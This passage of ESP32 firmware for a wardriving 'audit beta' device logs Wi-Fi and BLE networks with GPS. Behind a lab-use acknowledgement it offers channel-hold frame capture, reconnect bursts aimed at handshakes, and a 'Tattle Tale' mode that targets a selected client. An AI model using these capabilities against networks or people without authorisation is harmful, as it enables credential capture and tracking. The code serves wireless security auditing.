  if (result == WIFI_SCAN_RUNNING) return;
  wifiScanPending = false;
  app.wifiScanInProgress = false;
  if (result == WIFI_SCAN_FAILED) {
    app.wifiScanFailed = true;
    WiFi.scanDelete();
#if defined(FIGLICIOUS_CYD28_2USB)
    Serial.printf("CYD Wi-Fi scan failed; heap %u bytes\n", ESP.getFreeHeap());
#endif
    startBleScan();
    return;
  }
  app.wifiScanFailed = false;
  if (app.scanningEnabled) processWifiResults(result);
  WiFi.scanDelete();
  ++app.scanCount;
#if defined(FIGLICIOUS_CYD28_2USB)
  Serial.printf("CYD Wi-Fi scan %lu: %d networks, heap %u bytes\n",
                static_cast<unsigned long>(app.scanCount), result, ESP.getFreeHeap());
#endif
  startBleScan();
}

void loadPreferences() {
  prefs.begin("wardriver", true);
  app.honorNomap = prefs.getBool("nomap", true);
  app.labAcknowledged = prefs.getBool("labok", false);
  cueMode = prefs.getUChar("cue", 0);
#if defined(FIGLICIOUS_LITTLE_PIG)
  app.beepEnabled = prefs.getBool("beep-on", true);
  app.beepMuted = prefs.getBool("beep-mute", false);
  piezo.configure(app.beepEnabled, app.beepMuted);
#endif
  prefs.end();
  Preferences marks;
  if (marks.begin("fig-marks", true)) {
    strlcpy(app.watchedOuis, marks.getString("ouis", "").c_str(), sizeof(app.watchedOuis));
    marks.end();
  }
  app.labCheckboxChecked = false;
}

void saveLabAcknowledgement() {
  prefs.begin("wardriver", false);
  prefs.putBool("labok", true);
  prefs.end();
  app.labAcknowledged = true;
}

void prunePrivacyExcluded();

void handleUiAction(UiAction action) {
  if (action == UiAction::ToggleLabCheck) {
    app.labCheckboxChecked = !app.labCheckboxChecked;
    return;
  }
  if (action == UiAction::ConfirmLabUse) {
    if (app.labCheckboxChecked) saveLabAcknowledgement();
    return;
  }
  if (!app.labAcknowledged) return;

  switch (action) {
    case UiAction::ToggleScanning:
      if (app.reconnectActive) { finishReconnect("RECONNECT TEST STOPPED BY OPERATOR"); break; }
      if (app.tattle.active) { TattleTale::cancel(app, "Stopped by operator"); app.scanningEnabled = false; PacketCapture::stop(app); break; }
      app.scanningEnabled = !app.scanningEnabled;
      tripAnchored = false;
      if (app.scanningEnabled) requestPassiveScan();
      else if (app.bleScanInProgress) bleScan->stop();
      if (!app.scanningEnabled) { PacketCapture::stop(app); app.monitoringActive = false; }
      break;
    case UiAction::StartPassiveScan:
      app.scanningEnabled = true;
      requestPassiveScan();
      break;
    case UiAction::OpenSdBrowser:
      refreshSdDirectory();
      break;
    case UiAction::RetryStorage:
      TattleTale::cancel(app, "Storage retry requested");
      SightingHistory::flush(app);
      PacketCapture::retryStorage(app);
      if (!app.sdAvailable || app.logWriteFailed) { SD.end(); app.logPath[0] = 0; initializeStorage(); }
      else refreshSdDirectory();
      SightingHistory::begin(app);
      break;
    case UiAction::HoldWifiChannel: {
      if (app.tattle.active) { notice("FINISH TATTLE TALE OBSERVATION FIRST"); break; }
      if (app.reconnectActive) { notice("STOP THE CURRENT TEST FIRST"); break; }
      ContactObservation contact; char station[18];
      if (!ui.selectedWifiTarget(app, contact, station)) break;
      PacketCapture::stop(app); app.monitoringActive = false;
      app.captureChannel = contact.channel;
      holdChannelPending = true; holdChannelRequestedMs = millis();
      if (wifiScanPending) esp_wifi_scan_stop();
      if (app.bleScanInProgress) bleScan->stop();
      notice("PREPARING CHANNEL HOLD");
      break;
    }
    case UiAction::ResumeChannelScan:
      TattleTale::cancel(app, "Returned to channel discovery");
      if (app.reconnectActive) { notice("STOP THE CURRENT TEST FIRST"); break; }
      holdChannelPending = false;
      PacketCapture::stop(app);
      if (setCaptureChannel(0) == ESP_OK) { app.monitoringActive = false; app.captureChannel = 0; app.scanningEnabled = true; notice("ALL-CHANNEL DISCOVERY RESUMED"); }
      else notice("CANNOT RESUME SCAN / CHECK RADIO");
      break;
    case UiAction::SendReconnectBurst:
    case UiAction::SendReconnectHandshake:
      startReconnect();
      break;
    case UiAction::ProbeSelectedPmkid:
      notice("PASSIVE BETA / USE TATTLE TALE WATCH");
      break;
    case UiAction::MonitorSelectedWifi:
      selectMonitorTarget();
      break;
    case UiAction::ToggleWebUi:
      if (app.tattle.active) { notice("FINISH TATTLE TALE OBSERVATION FIRST"); break; }
      if (app.reconnectActive || wifiScanPending || app.bleScanInProgress) { notice("PAUSE SCANNING BEFORE CHANGING WEB WIFI"); break; }
      PacketCapture::stop(app); app.monitoringActive = false; app.captureChannel = 0; setCaptureChannel(0);
      PigWeb::toggle(app);
      break;
    case UiAction::StartTattleReveal:
    case UiAction::StartTattleReconnectWatch: {
      ContactObservation contact; char client[18];
      if (!ui.selectedWifiTarget(app, contact, client)) break;
      if (!TattleTale::start(app, contact.address, scopeForStation(client) == ReconnectScope::Client ? client : "", action == UiAction::StartTattleReveal ? 60 : 180, action == UiAction::StartTattleReconnectWatch)) notice("RESUME SCANNING / CHECK SD BEFORE TATTLE TALE");
      else { if (wifiScanPending) esp_wifi_scan_stop(); if (app.bleScanInProgress) bleScan->stop(); }
      break;
    }
    case UiAction::CancelTattle:
      TattleTale::cancel(app, "Stopped by operator");
      break;
    case UiAction::ToggleTrustedDevice: {
      ContactObservation contact;
      if (ui.selectedDevice(app, contact)) SightingHistory::setTrusted(app, SightingHistory::kindOf(contact), contact.address, !contact.trusted);
      break;
    }
    case UiAction::ExportCsv:
      exportCsv();
      break;
    case UiAction::TogglePrivacyNomap:
      app.honorNomap = !app.honorNomap;
      prunePrivacyExcluded();
      prefs.begin("wardriver", false);
      prefs.putBool("nomap", app.honorNomap);
      prefs.end();
      break;
    case UiAction::SetCueSilent: cueMode = 0; break;
    case UiAction::SetCueBeep: cueMode = 1; break;
    case UiAction::SetCueVibration: cueMode = 2; break;
    case UiAction::SetCueBoth: cueMode = 3; break;
    default: break;
  }

  if (action == UiAction::SetCueSilent || action == UiAction::SetCueBeep ||
      action == UiAction::SetCueVibration || action == UiAction::SetCueBoth) {
    prefs.begin("wardriver", false);
    prefs.putUChar("cue", cueMode);
    prefs.end();
  }
}

void initializeRadios() {
  // Station mode with no connection; all Wi-Fi discovery requests are passive.
  WiFi.persistent(false);
  WiFi.setAutoReconnect(false);
  app.wifiReady = WiFi.mode(WIFI_STA);
  if (app.wifiReady) {
    esp_wifi_set_storage(WIFI_STORAGE_RAM); esp_wifi_set_ps(WIFI_PS_NONE);
    uint8_t auditMac[6];
    esp_fill_random(auditMac, sizeof(auditMac));
    auditMac[0] = (auditMac[0] & 0xFC) | 0x02; // locally administered, unicast
    if (esp_wifi_stop() != ESP_OK || esp_wifi_set_mac(WIFI_IF_STA, auditMac) != ESP_OK ||
        esp_wifi_start() != ESP_OK) {
      Serial.println("Could not set randomized audit station MAC");
      app.wifiReady = false;
    }
    uint8_t mac[6];
    if (app.wifiReady && esp_wifi_get_mac(WIFI_IF_STA, mac) == ESP_OK) {
      snprintf(app.observerMac, sizeof(app.observerMac), "%02X:%02X:%02X:%02X:%02X:%02X", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    } else app.wifiReady = false;
  }

  // BLE scan mode remains passive; Classic Bluetooth is not available on C5.
#if defined(FIGLICIOUS_CYD28_2USB) && !defined(FIGLICIOUS_CYD28_ENABLE_BLE)
  // This ESP32/Arduino Bluedroid build panics in BTU_StartUp with little heap
  // left after Wi-Fi and SD startup. Keep Wi-Fi discovery available by default.
  Serial.printf("CYD Wi-Fi %s; BLE disabled after Bluedroid boot panic; heap %u bytes\n",
                app.wifiReady ? "ready" : "failed", ESP.getFreeHeap());
  return;
#else
#if defined(FIGLICIOUS_CYD28_2USB)
  const esp_err_t releaseResult = esp_bt_mem_release(ESP_BT_MODE_CLASSIC_BT);
  if (releaseResult != ESP_OK) {
    Serial.printf("Unable to release unused Classic Bluetooth memory: %s\n", esp_err_to_name(releaseResult));
    return;
  }
  if (!btStartMode(BT_MODE_BLE)) {
    Serial.println("BLE controller initialization failed");
    return;
  }
  Serial.printf("BLE startup: free heap %u bytes\n", ESP.getFreeHeap());
#endif
  if (!BLEDevice::init("FIGlicious")) {
    Serial.println("BLE initialization failed");
    return;
  }
  bleScan = BLEDevice::getScan();
  if (bleScan) {
#if defined(FIGLICIOUS_CYD28_2USB)
    // Bluedroid retains every result unless duplicates are requested.
    bleScan->setAdvertisedDeviceCallbacks(&cydBleCallbacks, true, false);
#endif
    bleScan->setActiveScan(false);
    bleScan->setInterval(160);
    bleScan->setWindow(80);
    app.bleAvailable = true;
  }
#endif
}

void initializeGps() {
  app.gps.receiverConfigured = pins.gpsRx >= 0;
  if (app.gps.receiverConfigured) gpsUart.begin(kGpsBaud, SERIAL_8N1, pins.gpsRx, pins.gpsTx);
}

void initializeSharedBusPins() {
  // Keep every active-low peripheral deselected while SPI and display start.
  if (pins.tftCs >= 0) pinMode(pins.tftCs, OUTPUT);
  if (pins.touchCs >= 0) pinMode(pins.touchCs, OUTPUT);
  pinMode(pins.sdCs, OUTPUT);
  if (pins.nrfCsn >= 0) pinMode(pins.nrfCsn, OUTPUT);
  if (pins.ccCs >= 0) pinMode(pins.ccCs, OUTPUT);
  if (pins.tftCs >= 0) digitalWrite(pins.tftCs, HIGH);
  if (pins.touchCs >= 0) digitalWrite(pins.touchCs, HIGH);
  digitalWrite(pins.sdCs, HIGH);
  if (pins.nrfCsn >= 0) digitalWrite(pins.nrfCsn, HIGH);
  if (pins.ccCs >= 0) digitalWrite(pins.ccCs, HIGH);
  if (pins.nrfCe >= 0) { pinMode(pins.nrfCe, OUTPUT); digitalWrite(pins.nrfCe, LOW); }
#if defined(FIGLICIOUS_LITTLE_PIG)
  SPI.begin(pins.spiSck, pins.spiMiso, pins.spiMosi, -1);
#elif defined(FIGLICIOUS_CYD28)
  pinMode(pins.touchSck, OUTPUT); digitalWrite(pins.touchSck, LOW);
  pinMode(pins.touchMosi, OUTPUT); digitalWrite(pins.touchMosi, LOW);
  pinMode(pins.touchMiso, INPUT);
#endif
}

void refreshUi() {
#if defined(FIGLICIOUS_LITTLE_PIG)
  if (app.headless) {
    static uint32_t lastOledRetryMs = 0;
    if (millis() - lastOledRetryMs < 3000) return;
    lastOledRetryMs = millis();
    if (!littleUi.begin(Wire, pins)) {
      Serial.printf("OneFig OLED retry failed: I2C status %u\n", littleUi.lastI2cError());
      return;
    }
    app.headless = false;
    Serial.printf("OneFig OLED recovered at 0x%02X\n", littleUi.address());
  }
#else
  if (app.headless) return;
#endif
  if (millis() - lastUiDraw < kUiRefreshMs) return;
  lastUiDraw = millis();
#if defined(FIGLICIOUS_LITTLE_PIG)
  if (!littleUi.draw(app)) {
    app.headless = true;
    Serial.printf("OLED communication failed / headless mode: I2C status %u\n", littleUi.lastI2cError());
    if (app.bluetoothEnabled && !BleWebBridge::disable(app))
      Serial.println("Failed to disable BLE after OLED failure");
  }
#else
  ui.draw(app);
#endif
}

void pollTouch() {
#if !defined(FIGLICIOUS_LITTLE_PIG)
  if (app.headless) return;
  uint16_t x = 0, y = 0;
  const bool down = readCalibratedTouch(x, y);
  if (down && !touchWasDown) {
    touchWasDown = true;
    touchDownAt = millis();
    touchDownX = x;
    touchDownY = y;
  } else if (down && touchWasDown) {
    // Keep the initial press point; touch jitter should not change the target.
  } else if (!down && touchWasDown) {
    const uint32_t held = millis() - touchDownAt;
    const UiAction action = ui.handleTouch(touchDownX, touchDownY, held, app);
    handleUiAction(action);
    touchWasDown = false;
    ui.draw(app);
    lastUiDraw = millis();
  }
#endif
}

#if defined(FIGLICIOUS_LITTLE_PIG)
void savePiezoSettings() {
  prefs.begin("wardriver", false);
  prefs.putBool("beep-on", app.beepEnabled);
  prefs.putBool("beep-mute", app.beepMuted);
  prefs.end();
}

void pollButton() {
  const ButtonEvent event = buttonInput.update(digitalRead(pins.button) == LOW, millis());
  if (event == ButtonEvent::None) return;
  Serial.printf("OneFig button event %u on GPIO %d\n", static_cast<unsigned>(event), pins.button);
  if (!app.labAcknowledged) {
    if (event == ButtonEvent::ShortPress) {
      littleUi.nextSetupPage();
      piezo.cue(PiezoCue::Button);
    } else if (event == ButtonEvent::LongPress || event == ButtonEvent::SettingsHold) {
      if (!app.labCheckboxChecked) {
        app.labCheckboxChecked = true;
        if (littleUi.page() == LittlePigUI::Page::Wifi24) littleUi.nextSetupPage();
      } else {
        saveLabAcknowledgement();
        app.labCheckboxChecked = false;
      }
      piezo.cue(PiezoCue::Button);
    }
    lastUiDraw = 0;
    return;
  }
  if (event == ButtonEvent::ShortPress) {
    if (littleUi.page() == LittlePigUI::Page::Settings) littleUi.nextSetting();
    else littleUi.nextPage();
    piezo.cue(PiezoCue::Button);
  } else if (event == ButtonEvent::DoublePress) {
    piezo.toggleMuted(); app.beepMuted = piezo.muted(); savePiezoSettings();
    if (app.beepMuted) { noTone(pins.buzzer); piezoToneUntil = 0; }
    else piezo.cue(PiezoCue::Button);
  } else if (event == ButtonEvent::SettingsHold) {
    littleUi.openSettings(); piezo.cue(PiezoCue::Button);
  } else if (littleUi.page() == LittlePigUI::Page::Settings) {
    if (littleUi.setting() == 0) {
      const bool enable = !app.beepEnabled || app.beepMuted;
      piezo.setEnabled(enable); piezo.setMuted(false);
      app.beepEnabled = enable; app.beepMuted = false; savePiezoSettings();
      if (!enable) { noTone(pins.buzzer); piezoToneUntil = 0; }
      else piezo.cue(PiezoCue::Button);
    } else if (littleUi.setting() == 1) {
      if (app.bluetoothEnabled) {
        if (!BleWebBridge::disable(app)) { Serial.println("BLE disable failed"); notice("BLE DISABLE FAILED"); piezo.cue(PiezoCue::Error); }
      } else if (app.bleScanInProgress) {
        notice("WAIT FOR BLE SCAN TO FINISH"); piezo.cue(PiezoCue::Error);
      } else if (!BleWebBridge::enable(app)) {
        Serial.println("BLE enable failed"); notice("BLE ENABLE FAILED"); piezo.cue(PiezoCue::Error);
      } else piezo.cue(PiezoCue::Button);
    } else {
      littleUi.nextPage(); piezo.cue(PiezoCue::Button);
    }
  } else {
    handleUiAction(UiAction::ToggleScanning); piezo.cue(PiezoCue::Button);
  }
  lastUiDraw = 0;
}

void pollPiezo() {
  if (!app.beepAvailable || (piezoToneUntil && static_cast<int32_t>(millis() - piezoToneUntil) < 0)) return;
  piezoToneUntil = 0;
  PiezoTone next;
  if (piezo.next(next)) {
    tone(pins.buzzer, next.frequency, next.durationMs);
    piezoToneUntil = millis() + next.durationMs + 15;
  }
}

void pollFeedbackEvents() {
  static uint32_t networks = 0, visits = 0, alerts = 0, lastNetwork = 0;
  if (networks != app.newNetworkEvents) {
    networks = app.newNetworkEvents;
    if (!lastNetwork || millis() - lastNetwork >= 2000) {
      lastNetwork = millis();
      piezo.cue(PiezoCue::Network);
    }
  }
  if (visits != app.webVisitEvents) { visits = app.webVisitEvents; piezo.cue(PiezoCue::WebVisit); }
  if (alerts != app.ouiAlertEvents) { alerts = app.ouiAlertEvents; piezo.cue(PiezoCue::OuiAlert); }
}
#endif

void prunePrivacyExcluded() {
  uint8_t out = 0;
  for (uint8_t i = 0; i < app.contactCount; ++i) {
    if (privacyExcluded(app.contacts[i].name)) continue;
    if (out != i) app.contacts[out] = app.contacts[i];
    ++out;
  }
  app.contactCount = out;
}

}  // namespace

void setup() {
  Serial.begin(115200);
  Serial.printf("FIGlicious %s / %s audit beta\n", PIG_VERSION, kBoardModel);
  delay(50);
  loadPreferences();
  initializeSharedBusPins();
#if defined(FIGLICIOUS_LITTLE_PIG)
  app.headless = !littleUi.begin(Wire, pins);
  if (app.headless) Serial.printf("No OLED detected / headless mode: I2C status %u\n", littleUi.lastI2cError());
  else Serial.printf("OLED responding at 0x%02X (SSD1306 driver)\n", littleUi.address());
  pinMode(pins.button, INPUT_PULLUP);
  buttonInput.reset(digitalRead(pins.button) == LOW, millis());
  Serial.printf("OneFig button GPIO %d initial %s\n", pins.button, buttonInput.pressed() ? "pressed" : "released");
  pinMode(pins.buzzer, OUTPUT); digitalWrite(pins.buzzer, LOW); app.beepAvailable = true;
  if (!app.headless && !littleUi.draw(app, true)) { app.headless = true; Serial.println("OLED communication failed / headless mode"); }
#else
#if defined(FIGLICIOUS_CYD28)
  app.headless = !ui.begin(displaySpi, pins);
#if defined(FIGLICIOUS_CYD28_2USB)
  Serial.println(app.headless ? "Display initialization failed" : "ST7789 configured / display not verified");
#else
  Serial.println(app.headless ? "No ILI9341 display detected / headless mode" : "ILI9341 display detected");
#endif
#else
  app.headless = !ui.begin(SPI, pins);
#if defined(FIGLICIOUS_NM_C5_CYD)
  Serial.println(app.headless ? "Display initialization failed" : "ST7789 configured / display not verified");
#else
  Serial.println(app.headless ? "No display detected / headless mode" : "ST7796 display detected");
#endif
#endif
  ui.drawLoading(app, 1);
#endif
  initializeStorage();
#if !defined(FIGLICIOUS_LITTLE_PIG)
  ui.drawLoading(app, 2);
#endif
  initializeGps();
  pollGps();
#if !defined(FIGLICIOUS_LITTLE_PIG)
  ui.drawLoading(app, 3);
#endif
  initializeRadios();
  SightingHistory::begin(app);
  PigWeb::begin(app, handleUiAction);
  pollGps();
#if !defined(FIGLICIOUS_LITTLE_PIG)
  ui.drawLoading(app, 4);
#endif
  // Briefly show the completed checks while continuing to service GPS.
  const uint32_t readyAt = millis();
  while (millis() - readyAt < 650) { pollGps(); delay(5); }
#if !defined(FIGLICIOUS_LITTLE_PIG)
  if (pins.touchCs >= 0) { pinMode(pins.touchCs, OUTPUT); digitalWrite(pins.touchCs, HIGH); }
  if (!app.headless && !loadTouchCalibration()) {
    if (!calibrateTouch()) {
      ui.drawCalibrationError();
      app.headless = true;
      Serial.println("Touch calibration failed / headless mode");
    }
  }
#endif

#if defined(FIGLICIOUS_LITTLE_PIG)
  if (!app.webEnabled) PigWeb::toggle(app);
#else
  if (app.headless && !app.webEnabled) PigWeb::toggle(app);
#endif
  app.runStartedMs = millis();
#if defined(FIGLICIOUS_LITTLE_PIG)
  if (!app.headless && !littleUi.draw(app, true)) { app.headless = true; Serial.println("OLED communication failed / headless mode"); }
  piezo.cue(PiezoCue::Boot);
#else
  ui.draw(app, true);
#endif
  lastUiDraw = millis();
}

void loop() {
  pollGps();
  PigWeb::poll(app);
  SightingHistory::poll(app);
  PacketCapture::poll(app);
  pollReconnect();
  TattleTale::poll(app);
  pollWifiScan();
  pollBleScan();
  pollTouch();
#if defined(FIGLICIOUS_LITTLE_PIG)
  static uint32_t lastBleShutdownAttempt = 0;
  if (app.headless && app.bluetoothEnabled && millis() - lastBleShutdownAttempt >= 1000) {
    lastBleShutdownAttempt = millis();
    if (!BleWebBridge::disable(app)) Serial.println("BLE shutdown retry failed");
  }
  if (!app.headless) BleWebBridge::poll(app);
  pollButton();
  pollFeedbackEvents();
  pollPiezo();
#endif
  if (holdChannelPending && !app.reconnectActive) {
    if (!wifiScanPending && !app.bleScanInProgress) {
      const esp_err_t result = setCaptureChannel(app.captureChannel);
      holdChannelPending = false;
      if (result == ESP_OK) notice("CHANNEL HELD / RECEIVING WIFI FRAMES");
      else { PacketCapture::stop(app); app.monitoringActive = false; app.captureChannel = 0; setCaptureChannel(0); notice("CHANNEL HOLD FAILED / SCANNING RESUMED"); }
    } else if (millis() - holdChannelRequestedMs > 3000) {
      holdChannelPending = false; PacketCapture::stop(app); app.monitoringActive = false; app.captureChannel = 0; notice("CHANNEL HOLD CANCELLED / SCAN BUSY");
    }
  }
  if (app.scanningEnabled && !app.captureChannel && !app.reconnectActive && !wifiScanPending && !app.bleScanInProgress && millis() - lastScanRequest >= 500) requestPassiveScan();
  if (millis() - lastLogRefresh > kLogRefreshMs) {
    lastLogRefresh = millis();
    if (app.sdAvailable) refreshSdDirectory();
  }
  refreshUi();
  delay(4);
}

